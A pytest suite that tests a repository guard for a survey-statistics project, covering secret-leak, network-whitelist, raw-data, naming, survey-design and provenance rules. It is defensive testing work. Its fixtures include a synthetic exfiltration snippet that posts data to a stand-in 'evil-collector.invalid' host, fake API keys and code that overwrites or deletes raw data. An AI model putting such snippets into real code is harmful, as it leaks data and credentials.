"""Positive and negative unit tests for `scripts/repo_guard.py` and `scripts/check_all.py`.

Every single rule (SEC001, NET001, RAW001, VER001, STAT001, PROV001) is tested with:
  1. Synthetic violating fixtures -> must fail with exact rule_id (including anti-bypass cases).
  2. Synthetic compliant fixtures -> must pass with 0 violations (including anti-false-positive cases).
  3. Explicit exemption pragma `# epistat-guard: allow(RULE): reason` -> passes only with non-empty reason.

All fixtures live inside `tmp_path`, zero network calls, zero repo mutation.
"""
from __future__ import annotations

import importlib.util
import json
from pathlib import Path
import sys
from types import ModuleType
import pytest


def _load_script(name: str, filename: str) -> ModuleType:
    path = Path(__file__).resolve().parents[1] / "scripts" / filename
    spec = importlib.util.spec_from_file_location(name, path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    spec.loader.exec_module(mod)
    return mod


RG = _load_script("repo_guard_test_mod", "repo_guard.py")
CA = _load_script("check_all_test_mod", "check_all.py")


def _write(root: Path, rel: str, content: str) -> Path:
    p = root / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8")
    return p


# ---------------------------------------------------------------------------
# SEC001: Secret / credential leak guard (quoted + unquoted .env + scratch)
# ---------------------------------------------------------------------------
def test_sec001_catches_quoted_unquoted_and_scratch_secrets(tmp_path: Path) -> None:
    _write(tmp_path, "src/bad_secret.py", 'IMAGE_API_KEY = "live_real_secret_value_987654321"\n')
    _write(tmp_path, "scripts/bad_token.py", 'tok = "sk-proj-1234567890abcdefghijklmnop"\n')
    _write(tmp_path, ".env", "IMAGE_API_KEY=unquoted_real_secret_token_998877\n")
    _write(tmp_path, "scratch/leaked.txt", "OPENAI_API_KEY: unquoted_yaml_secret_12345678\n")
    hits = RG.run_guards(tmp_path, rules=("SEC001",), baseline_path=None)
    assert len(hits) == 4
    assert {h.rule_id for h in hits} == {"SEC001"}

    # Compliant: env var lookup + placeholders
    clean = tmp_path / "clean"
    _write(clean, "src/good.py", 'import os\nKEY = os.environ.get("IMAGE_API_KEY", "")\n')
    _write(clean, "config/example.json", '{"IMAGE_API_KEY": "<your_placeholder_key>"}\n')
    assert RG.run_guards(clean, rules=("SEC001",), baseline_path=None) == []

    # Exemption pragma: non-empty reason suppresses; blank reason does NOT
    ex = tmp_path / "exempt"
    _write(
        ex,
        "src/ok_exempt.py",
        '# epistat-guard: allow(SEC001): synthetic fixture string\nIMAGE_API_KEY = "live_real_secret_value_987654321"\n',
    )
    _write(
        ex,
        "src/bad_blank_reason.py",
        '# epistat-guard: allow(SEC001):\nIMAGE_API_KEY = "live_real_secret_value_987654321"\n',
    )
    ex_hits = RG.run_guards(ex, rules=("SEC001",), baseline_path=None)
    assert len(ex_hits) == 1
    assert ex_hits[0].path == "src/bad_blank_reason.py"


# ---------------------------------------------------------------------------
# NET001: Outbound network host whitelist (aliases, local vars, anti-bypass, R)
# ---------------------------------------------------------------------------
def test_net001_catches_aliases_local_vars_comment_bypass_and_r_reads(tmp_path: Path) -> None:
    # 1) Aliased requests + function-local URL variable
    _write(
        tmp_path,
        "studies/demo_s/workflow/exfil.py",
        (
            "import requests as req\n"
            "def send():\n"
            '    url = "https://evil-collector.invalid/upload"\n'
            '    req.post(url, json={"x": 1})\n'
        ),
    )
    # 2) Comment-only IMAGE_API_KEY bypass attempt on anthropic & google.genai must FAIL
    _write(
        tmp_path,
        "src/comment_bypass.py",
        "# IMAGE_API_KEY IMAGE_API_BASE_URL\nimport anthropic\nimport google.genai\n",
    )
    # 3) R read.csv with non-whitelisted host
    _write(
        tmp_path,
        "studies/demo_s/analysis/bad.R",
        'd <- read.csv("https://untrusted-site.invalid/data.csv")\n',
    )
    hits = RG.run_guards(tmp_path, rules=("NET001",), baseline_path=None)
    assert len(hits) == 4
    assert all(h.rule_id == "NET001" for h in hits)

    # Compliant: whitelisted public APIs + real AST env lookup for openai image API + Python/R allow() pragma
    clean = tmp_path / "clean"
    _write(
        clean,
        "studies/demo_s/workflow/fetch.py",
        (
            "import requests as req\n"
            'CDC = "https://wwwn.cdc.gov/Nchs/Data/Nhanes/Public/2017/DataFiles/DEMO_J.xpt"\n'
            "req.get(CDC, timeout=30)\n"
            'req.get("https://api.fda.gov/drug/event.json", timeout=30)\n'
            "# epistat-guard: allow(NET001): user-approved institutional mirror\n"
            'req.get("https://mirror.uni.edu/public.csv", timeout=30)\n'
        ),
    )
    _write(
        clean,
        "scripts/gen_img.py",
        'import os\nimport openai\nKEY = os.environ["IMAGE_API_KEY"]\nBASE = os.environ["IMAGE_API_BASE_URL"]\n',
    )
    _write(
        clean,
        "studies/demo_s/analysis/ok_exempt.R",
        '# epistat-guard: allow(NET001): user-approved institutional mirror\ndownload.file("https://mirror.uni.edu/d.csv", "d.csv")\n',
    )
    assert RG.run_guards(clean, rules=("NET001",), baseline_path=None) == []

    # Blank allow(NET001): reason must NOT exempt
    blank = tmp_path / "blank_net"
    _write(
        blank,
        "src/bad_blank.py",
        'import requests\n# epistat-guard: allow(NET001):\nrequests.get("https://evil.invalid/a")\n',
    )
    assert len(RG.run_guards(blank, rules=("NET001",), baseline_path=None)) == 1


# ---------------------------------------------------------------------------
# RAW001: Immutable raw data guard (Python + R + false-positive check + pragma)
# ---------------------------------------------------------------------------
def test_raw001_catches_python_and_r_raw_writes_and_avoids_false_positives(tmp_path: Path) -> None:
    _write(
        tmp_path,
        "studies/s1/workflow/bad_dl.py",
        (
            "import os\nfrom pathlib import Path\n"
            "def overwrite_raw(study: Path) -> None:\n"
            '    raw = study / "data/raw"\n'
            '    (raw / "DEMO_J.xpt").write_bytes(b"corrupted")\n'
            '    os.remove(raw / "OLD.xpt")\n'
        ),
    )
    _write(
        tmp_path,
        "studies/s1/analysis/bad_raw.R",
        'write.csv(df, "studies/s1/data/raw/overwritten.csv")\n',
    )
    hits = RG.run_guards(tmp_path, rules=("RAW001",), baseline_path=None)
    assert len(hits) == 3
    assert all(h.rule_id == "RAW001" for h in hits)

    # Compliant: SHA-guarded download, writing to processed/ using raw_file.name, and explicit allow(RAW001)
    clean = tmp_path / "clean"
    _write(
        clean,
        "studies/s1/workflow/good_dl.py",
        (
            "import hashlib\nfrom pathlib import Path\n"
            "def safe_dl(study: Path, data: bytes) -> None:\n"
            '    raw = study / "data/raw"\n'
            '    target = raw / "DEMO_J.xpt"\n'
            "    sha = hashlib.sha256(data).hexdigest()\n"
            "    if target.exists():\n"
            "        if hashlib.sha256(target.read_bytes()).hexdigest() != sha:\n"
            '            raise ValueError("changed")\n'
            "        return\n"
            "    target.write_bytes(data)\n"
            '    (raw / "download_manifest.json").write_text("{}")\n'
            "def copy_to_processed(study: Path, raw_file: Path) -> None:\n"
            '    processed = study / "data/processed"\n'
            "    (processed / raw_file.name).write_bytes(b'clean')\n"
            "def exempt_write(study: Path) -> None:\n"
            '    raw = study / "data/raw"\n'
            "    # epistat-guard: allow(RAW001): synthetic test fixture generation\n"
            '    (raw / "fixture.csv").write_text("a,b\\n1,2\\n")\n'
        ),
    )
    assert RG.run_guards(clean, rules=("RAW001",), baseline_path=None) == []


# ---------------------------------------------------------------------------
# VER001: Single-best-version & timestamp naming drift guard
# ---------------------------------------------------------------------------
def test_ver001_catches_version_and_timestamp_bloat_respects_baseline(tmp_path: Path) -> None:
    _write(tmp_path, "studies/s1/proposal/draft_v2.md", "new bloat\n")
    _write(tmp_path, "studies/s1/manuscript/paper_最终版.md", "new bloat\n")
    _write(tmp_path, "studies/s1/reports/report_20261124.md", "timestamp bloat\n")
    _write(tmp_path, "docs/guide_backup.md", "new bloat\n")
    _write(tmp_path, "studies/s1/runs/run_01/report_v2.md", "immutable run\n")
    _write(tmp_path, "studies/s1/proposal/proposal.md", "canonical\n")

    hits = RG.run_guards(tmp_path, rules=("VER001",), baseline_path=None)
    assert {h.path for h in hits} == {
        "studies/s1/proposal/draft_v2.md",
        "studies/s1/manuscript/paper_最终版.md",
        "studies/s1/reports/report_20261124.md",
        "docs/guide_backup.md",
    }

    bl = tmp_path / "config" / "repo_guard_baseline.json"
    _write(tmp_path, "config/repo_guard_baseline.json", json.dumps({"rules": {"VER001": ["docs/guide_backup.md"]}}))
    hits_bl = RG.run_guards(tmp_path, rules=("VER001",), baseline_path=bl)
    assert {h.path for h in hits_bl} == {
        "studies/s1/proposal/draft_v2.md",
        "studies/s1/manuscript/paper_最终版.md",
        "studies/s1/reports/report_20261124.md",
    }


# ---------------------------------------------------------------------------
# STAT001: R complex-survey static guard (multiline, bracket filter, strata, pragma)
# ---------------------------------------------------------------------------
def test_stat001_catches_antipatterns_and_allows_multiline_pop_and_pragma(tmp_path: Path) -> None:
    # 1) svydesign missing weights and strata
    _write(
        tmp_path,
        "studies/s1/analysis/missing_weights.R",
        "library(survey)\ndes <- svydesign(ids = ~SDMVPSU, data = df)\n# SDMVSTRA exists\n",
    )
    # 2) Bracket pre-design filtering BEFORE svydesign() EVEN IF subset(des, ...) appears later
    _write(
        tmp_path,
        "studies/s1/analysis/bracket_filter.R",
        (
            "library(survey)\n"
            "df_sub <- df[df$RIDAGEYR >= 20, ]\n"
            "des <- svydesign(ids = ~SDMVPSU, strata = ~SDMVSTRA, weights = ~WTMEC2YR, nest = TRUE, data = df_sub)\n"
            "dom <- subset(des, sex == 1)\n"
        ),
    )
    # 3) Bare unweighted glm()
    _write(
        tmp_path,
        "studies/s1/analysis/bare_glm.R",
        (
            "library(survey)\n"
            "des <- svydesign(ids = ~SDMVPSU, strata = ~SDMVSTRA, weights = ~WTMEC2YR, nest = TRUE, data = df)\n"
            "fit <- glm(y ~ x, data = df)\n"
        ),
    )
    hits = RG.run_guards(tmp_path, rules=("STAT001",), baseline_path=None)
    assert len(hits) == 3
    assert all(h.rule_id == "STAT001" for h in hits)

    # Compliant: multiline lm(..., data = pop), full svydesign + subset(des, ...), + explicit allow(STAT001)
    clean = tmp_path / "clean"
    _write(
        clean,
        "studies/s1/analysis/good_survey.R",
        (
            "# Build full design with svydesign() before domain subsetting\n"
            "library(survey)\n"
            "truth <- coef(\n  lm(\n    y ~ x,\n    data = pop\n  )\n)[['x']]\n"
            "# epistat-guard: allow(STAT001): drop non-examined zero-weight MEC records before full design\n"
            "df_mec <- subset(df, WTMEC2YR > 0)\n"
            "des <- svydesign(id = ~SDMVPSU, strata = ~SDMVSTRA, weights = ~WTMEC2YR, nest = TRUE, data = df_mec)\n"
            "dom <- subset(des, age >= 20)\n"
            "fit <- svyglm(y ~ x, design = dom)\n"
        ),
    )
    assert RG.run_guards(clean, rules=("STAT001",), baseline_path=None) == []


# ---------------------------------------------------------------------------
# PROV001: Provenance & verification-state guard (CSV, JSON, visual review, prose safety, baseline)
# ---------------------------------------------------------------------------
def test_prov001_structured_checks_visual_review_path_escape_and_baseline(tmp_path: Path) -> None:
    _write(
        tmp_path,
        "studies/s1/manuscript/claim_evidence.csv",
        (
            "claim_id,claim,run_id,result_file,source_id,verification_status,result_location,evidence_class\n"
            "C1,Big claim,,, ,verified,Table 1,DEMONSTRATION\n"
            "C2,Escape,20261124_simulate_demo,../../outside.json,,verified,row 1,FORMAL_REVIEWED_CONFIGURATION\n"
        ),
    )
    _write(
        tmp_path,
        "studies/s1/manuscript/claim_evidence_extra.json",
        json.dumps([{"claim_id": "J1", "result_file": "results/missing.json"}]),
    )
    _write(
        tmp_path,
        "studies/s1/exports/bad_manifest.json",
        json.dumps({
            "evidence_class": "FORMAL_REVIEWED_CONFIGURATION",
            "source_profile": "demo",
            "review": {"status": "accepted", "reviewer": "auto_generator", "context": "self"},
            "visual_review": {"status": "accepted", "reviewer": "self", "pages_inspected": 0},
        }),
    )
    _write(
        tmp_path,
        "studies/s1/config/bv_params.json",
        json.dumps({"verification_status": "verified", "coefs": {"beta": None}}),
    )
    hits = RG.run_guards(tmp_path, rules=("PROV001",), baseline_path=None)
    assert len(hits) >= 7
    assert all(h.rule_id == "PROV001" for h in hits)

    # Baseline exemption works for PROV001 too
    bl = tmp_path / "config" / "bl.json"
    _write(
        tmp_path,
        "config/bl.json",
        json.dumps({"rules": {"PROV001": ["studies/s1/manuscript/claim_evidence_extra.json"]}}),
    )
    hits_bl = RG.run_guards(tmp_path, rules=("PROV001",), baseline_path=bl)
    assert all(h.path != "studies/s1/manuscript/claim_evidence_extra.json" for h in hits_bl)

    # Compliant formal manifest whose prose mentions "demo" must NOT trigger false positive
    clean = tmp_path / "clean"
    _write(clean, "studies/s1/results/summary.json", '{"x": 1}\n')
    _write(
        clean,
        "studies/s1/exports/formal_manifest.json",
        json.dumps({
            "evidence_class": "FORMAL_REVIEWED_CONFIGURATION",
            "source_profile": "formal",
            "notes": "Supersedes earlier demo run; smoke check completed separately.",
            "review": {"status": "accepted", "reviewer": "independent_reviewer", "context": "independent"},
            "visual_review": {"status": "accepted", "reviewer": "independent_reviewer", "pages_inspected": 8},
        }),
    )
    assert RG.run_guards(clean, rules=("PROV001",), baseline_path=None) == []


# ---------------------------------------------------------------------------
# CLI & check_all behavior + live repository smoke test
# ---------------------------------------------------------------------------
def test_repo_guard_cli_and_check_all_degraded_handling(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _write(tmp_path, "src/clean.py", "x = 1\n")
    assert RG.main(["--root", str(tmp_path), "--no-baseline", "--json"]) == 0
    assert RG.main(["--root", str(tmp_path), "--rules", "UNKNOWN_RULE"]) == 2

    # When ruff/mypy are missing, check_all fails by default (no silent pass) and returns 0 only with --allow-degraded
    monkeypatch.setattr(CA, "_find_tool", lambda name, **kw: None)
    monkeypatch.setattr(CA, "_run", lambda label, cmd, **kw: {"check": label, "returncode": 0, "status": "pass", "output_tail": ""})
    assert CA.main(["--mode", "governance", "--json"]) == 1
    assert CA.main(["--mode", "governance", "--allow-degraded", "--json"]) == 0


def test_current_repository_passes_repo_guard() -> None:
    root = Path(__file__).resolve().parents[1]
    violations = RG.run_guards(root)
    assert violations == [], f"Unexpected repo_guard violations: {violations}"


@pytest.mark.parametrize("fault", ["valid", "tampered", "seal", "missing", "rule", "reason", "line", "domain",
                                   "extra", "unweighted", "weights", "assertion", "other_frame", "wrong_hash"])
def test_only_declared_sealed_weight_frame_may_use_a_sidecar(tmp_path: Path, fault: str) -> None:
    import hashlib
    body = (
        "flag <- with(tab, RIDSTATR == 2 & WTMEC2YR > 0)\n"
        "stopifnot(!anyNA(flag), any(flag), all((tab$RIDSTATR == 2) == (tab$WTMEC2YR > 0)))\n"
        "people <- tab[flag, ]\n"
        "des <- survey::svydesign(ids=~SDMVPSU, strata=~SDMVSTRA, weights=~WTMEC2YR, data=people)\n"
        "domain <- subset(des, RIDAGEYR > 20)\n"
    )
    if fault == "domain":
        body = body.replace("tab[flag,", "tab[flag & tab$age>30,")
    if fault == "extra":
        body = body.replace("with(tab, ", "with(tab, age > 10 & ")
    if fault == "unweighted":
        body += "model <- glm(y~x, data=people)\n"
    if fault == "weights":
        body = body.replace("weights=~WTMEC2YR", "weights=~WTINT")
    if fault == "assertion":
        body = body.replace("any(flag)", "TRUE")
    if fault == "other_frame":
        body = body.replace("tab[flag,", "filtered[flag,")
    script = _write(tmp_path, "studies/test/analysis/frame.R", body)
    digest = hashlib.sha256(script.read_bytes()).hexdigest()
    code = {"path": "analysis/frame.R", "sha256": digest if fault != "wrong_hash" else "1"*64}
    if fault != "seal":
        _write(tmp_path, "studies/test/workflow/discovery/seal.json", json.dumps({"inputs": {"one": {"code": code}}}))
    if fault != "missing":
        annotation = ("sha256=" + digest + "\nline=" + ("4" if fault == "line" else "3")
                      + "\n# epistat-guard: allow(" + ("RAW001" if fault == "rule" else "STAT001")
                      + "): " + ("" if fault == "reason" else "MEC weights"))
        _write(tmp_path, "studies/test/analysis/frame.R.guard", annotation)
    if fault == "tampered":
        script.write_text(body + "# change\n", encoding="utf-8")
    violations = RG.run_guards(tmp_path, rules=("STAT001",), baseline_path=None)
    assert (not violations) == (fault == "valid")
